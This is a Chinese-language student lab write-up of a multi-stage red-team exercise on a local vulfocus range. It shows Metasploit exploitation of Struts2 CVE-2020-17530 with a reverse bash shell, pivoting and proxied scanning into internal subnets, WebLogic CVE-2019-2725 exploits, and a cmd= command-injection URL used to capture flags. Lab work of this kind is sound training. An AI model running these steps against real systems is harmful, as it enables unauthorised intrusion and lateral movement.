# 基于红队视角下的基础网安实践训练

## DMZ（跨网段渗透）环境搭建
默认vulfocus环境已经搭建完成，具体参考黄玮老师的[*快速上手vulfocus*](https://github.com/c4pr1c3/ctf-games/tree/master/fofapro/vulfocus)

### DMZ实验环境中的网卡设置
| 网卡名称 | 子网 | 网关 | 范围 | 驱动 |
| --- | --- | --- | --- | --- |
| **DMZ** | 192.170.85.0/24 | 192.170.85.1 | local | bridge |
| **核心网络** | 192.169.84.0/24 | 192.169.84.1 | local | bridge |

### DMZ实验环境编排
![alt text](img/DMZ编排.png)<br>
如图所示，注意除入口靶标（**strusts2代码执行漏洞**）为`开放`状态外，其他容器均`不开放`。

### DMZ环境启动
![alt text](img/成功启动dmz环境.png)<br>
这里是**第一次**启动，之后因为某些报错而**多次**重启DMZ环境，因此后文中有开放端口出现的图片中，开放端口的值可能为其他值。自动替换为自己当前的开放端口值即可。

### 捕获指定容器的上下行流量
在**tmux**会话中执行命令：
```shell
container_name="<替换为目标容器名称或ID>"
docker run --rm --net=container:${container_name} -v ${PWD}/tcpdump/${container_name}:/tcpdump kaazing/tcpdump
```
![alt text](img/使用tmux进行多窗口抓包.png)<br>
方便后续攻击过程的**分析取证**环节。

## 三层靶标flag的获取
vulfocus宿主机的host-only网卡ip为`192.168.52.104`
攻击者主机的host-only网卡ip为`192.168.52.105`

### 入口靶标flag的获取：
1. 首先进入到唯一开放的入口靶标的访问地址中，访问`192.168.52.104:[开放端口]`,即可进入到入口靶标的web界面中，通过url拼接`/?id=2`，即可验证**struts2代码执行漏洞**(**CVE-2020-17530**)存在。<br>
![alt text](img/进入到dmz入口靶标中.png)
2. 启动攻击者主机，在攻击者主机中启动msfconsole，初始化数据库并建立工作区。
    ```shell
    # metasploit 基础配置
    # 更新 metasploit
    sudo apt install -y metasploit-framework

    # 初始化 metasploit 本地工作数据库
    sudo msfdb init

    # 启动 msfconsole
    msfconsole

    # 确认已连接 pgsql
    db_status

    # 建立工作区
    workspace -a demo
    ```
    ![alt text](img/启动msfconsole并建立工作区demo.png)
3. 在msf中搜索可用于**strusts2**漏洞的**exp**，并使用合适的**exp payload**，这里使用**reverse_bash**（反弹shell），执行
    ```msfconsole
    search strust2 type:exploit platform:unix
    use exploit/multi/http/struts2_multi_eval_ognl
    set payload payload/cmd/unix/reverse_bash
    ```
    查看**exp**可配置参数列表`show options`,根据自己的ip地址和开放端口号配置参数，如图
    ![alt text]![alt text](img/strusts2漏洞利用详细设置.png)
4. 子弹上膛，准备攻击：
    ```msfconsole
    exploit/run -j
    ```
    等待**exp**执行完成，即可拿到session，可通过`sessions -l`查看拿到的session，`sessions -i [sessionID]`进入到session中，即可进入到入口靶标的shell中执行攻击指令，如图
    ![alt text](img/成功攻破靶标1.png)<br>
    拿到了入口靶标的flag：
    `flag{bmhe58ed77f-a46d-40ed-a4e1-77e4a36b1b2c}`
### 内网一中的三主机靶标flag获取：
1. 通过`sessions -u [sessionID]`,将我们拿到的入口靶标的session升级为meterpreter的shell。进入到升级后的session中，执行`ipconfig/arp/route`等指令，发现内网1存在，并拿到入口靶标在内网1中的ip地址，为`192.170.85.5`
![alt text](img/拿到靶标1在内网1中的ip.png)
![alt text](img/内网1拓扑get.png)
2. 在入口靶标的meterpreter shell中，执行
    ```shell
    run autoroute -s 192.170.85.0/24
    run autoroute -p
    ```
    创建pivot路由后，返回msf主界面，执行：
    ```shell
    search portscan
    use auxiliary/scanner/portscan/tcp
    show options
    # 根据子网掩码推导
    set RHOSTS 192.170.85.2-254
    # 已知7001开放（上帝视角）
    set rport 7001
    # 已知7001开放
    set threads 10
    # 开始扫描
    run -j
    ```
    ![alt text](img/portscan详细设置.png)
    扫描到了`192.170.85.0/24`内网1中的三个主机，如图<br>
    ![alt text](img/通过靶标1扫描到内网1其他三个主机.png)<br>
    内网1中的其他三个主机的ip地址分别为`192.170.85.2`、`192.170.85.3`、`192.170.85.4`
3.  设置**socks5**代理，方便后续的扫描，执行：
    ```msfconsole
    search socks_proxy
    use auxiliary/server/socks_proxy
    run -j
    ```
    ![alt text](img/socks_proxy详细设置.png)
    攻击者主机新开一个ssh会话窗口，执行：
    ```shell
    # 检查 1080 端口服务开放情况
    sudo lsof -i tcp:1080 -l -n -P
    # 编辑 /etc/proxychains4.conf,将sock4及之后替换为“socks5 127.0.0.1 1080”
    sudo vim /etc/proxychains4.conf
    # 使用配置好的nmap进行扫描
    proxychains sudo nmap -vv -n -p 7001 -Pn -sT 192.170.85.2-5
    ```
    结果如图：<br>
    ![alt text](img/sock4改为socks5，看似端口为过滤实则开放.png)<br>
    扫描结果表明四个主机`7001`端口均为**过滤filtered**，但其实全部**开放**。
4. 进入到入口靶标升级后的session中，执行：
    ```shell
    curl http://192.170.85.2:7001 -vv
    curl http://192.170.85.3:7001 -vv
    curl http://192.170.85.4:7001 -vv
    ```
    ![alt text](img/通过curl证明网络层能够打通.png)
    返回404 Not Found，证明网络层能够打通,有了能够以入口靶标为立足点向内网1中其他三个主机攻击的可能性。
5. 已知内网1中三个主机均为**weblogic代码执行漏洞**（**CVE-2019-2725**），因此直接在msf中搜索CVE-2019-2725的exp，设置好payload后，分别对三个主机进行攻击：
    ```shell
    # search exploit
    search cve-2019-2725

    # getshell
    use 0
    show options
    set RHOSTS 192.170.85.2/3/4
    # 分别设置不同的靶机 IP 
    set lhost 192.168.52.105
    # 分别 run
    run -j
    ```
    ![alt text](img/成功攻破内网1中的靶标2.png)
    ![alt text](img/成功攻破内网1中的靶标3.png)
    ![alt text](img/成功攻破内网1中的靶标4.png)<br>
    分别拿到了三个靶标的flag：<br>
    `flag{bmhc3192722-a53a-40e7-aba9-3d1ad9074dbb}`<br>
    `flag{bmh5a9ecfa5-e82e-4223-b6b1-b98ad6dee705}`<br>
    `flag{bmh711be6a8-3f5e-4eb0-8388-a70b597cdd3b}`<br>

### 内网二的最终靶标flag获取：
1. 将内网1三个主机的session升级。分别进入到三个主机的**meterpreter shell**中，执行`ipconfig`指令，最终在ip为`192.170.85.3`中发现了藏得最深的内网2，其在内网2中的ip为`192.169.84.3`<br>
![alt text](img/发现了最深的内网2.png)<br>
2. 在该主机的**meterpreter shell**中，执行：
    ```shell
    # 对192.169.84.3相邻的ip进行测试，看看能否直接下载到内网2的flag文件，并查看内容
    wget http://192.169.84.2 -O /tmp/result && cat /tmp/result
    ```
    结果返回`index.php?cmd=ls /tmp`，提示我们应该在url后加上上述内容，拼接后执行即可得到flag，如图所示：
    ![alt text](img/通过与内网2连通的靶标，在shell界面不断试错和尝试后，抓取到了内网2中另一台靶标的flag.png)<br>
    得到最后一个flag为:
    `flag-{bmha04327ba-93c3-4548-8aa6-933bf28376d5}`

### 全部靶标flag都已成功get
![alt text](<img/所有 flag get.png>)

## 遇到的问题及解决办法
1. 登陆时正确输入用户名和密码，但是提示服务器内部错误，请联系管理员
    ![alt text](img/遇到问题1.png)<br>
    解决办法：`docker exec -it [容器ID] /bin/bash` 进入vulfocus容器，在容器中运行命令`redis-server &`,重新登录，成功进入网页。
2. 启动DMZ环境时，查看`docker ps`,发现三个**weblogic**远程代码执行漏洞容器均没有正常打开，通过`docker logs [容器ID]`查看日志，发现内存不足报错。
    解决办法：在`/etc/docker/daemon.json`中添加如下内容：
    ```json
    "default-ulimits": {
         "nofile": {
                 "Name": "nofile",
                 "Hard": 64000,
                 "Soft": 64000
         }
    }
    ```
    重启docker服务，重新启动DMZ环境, 成功启动三个**weblogic**远程代码执行漏洞容器。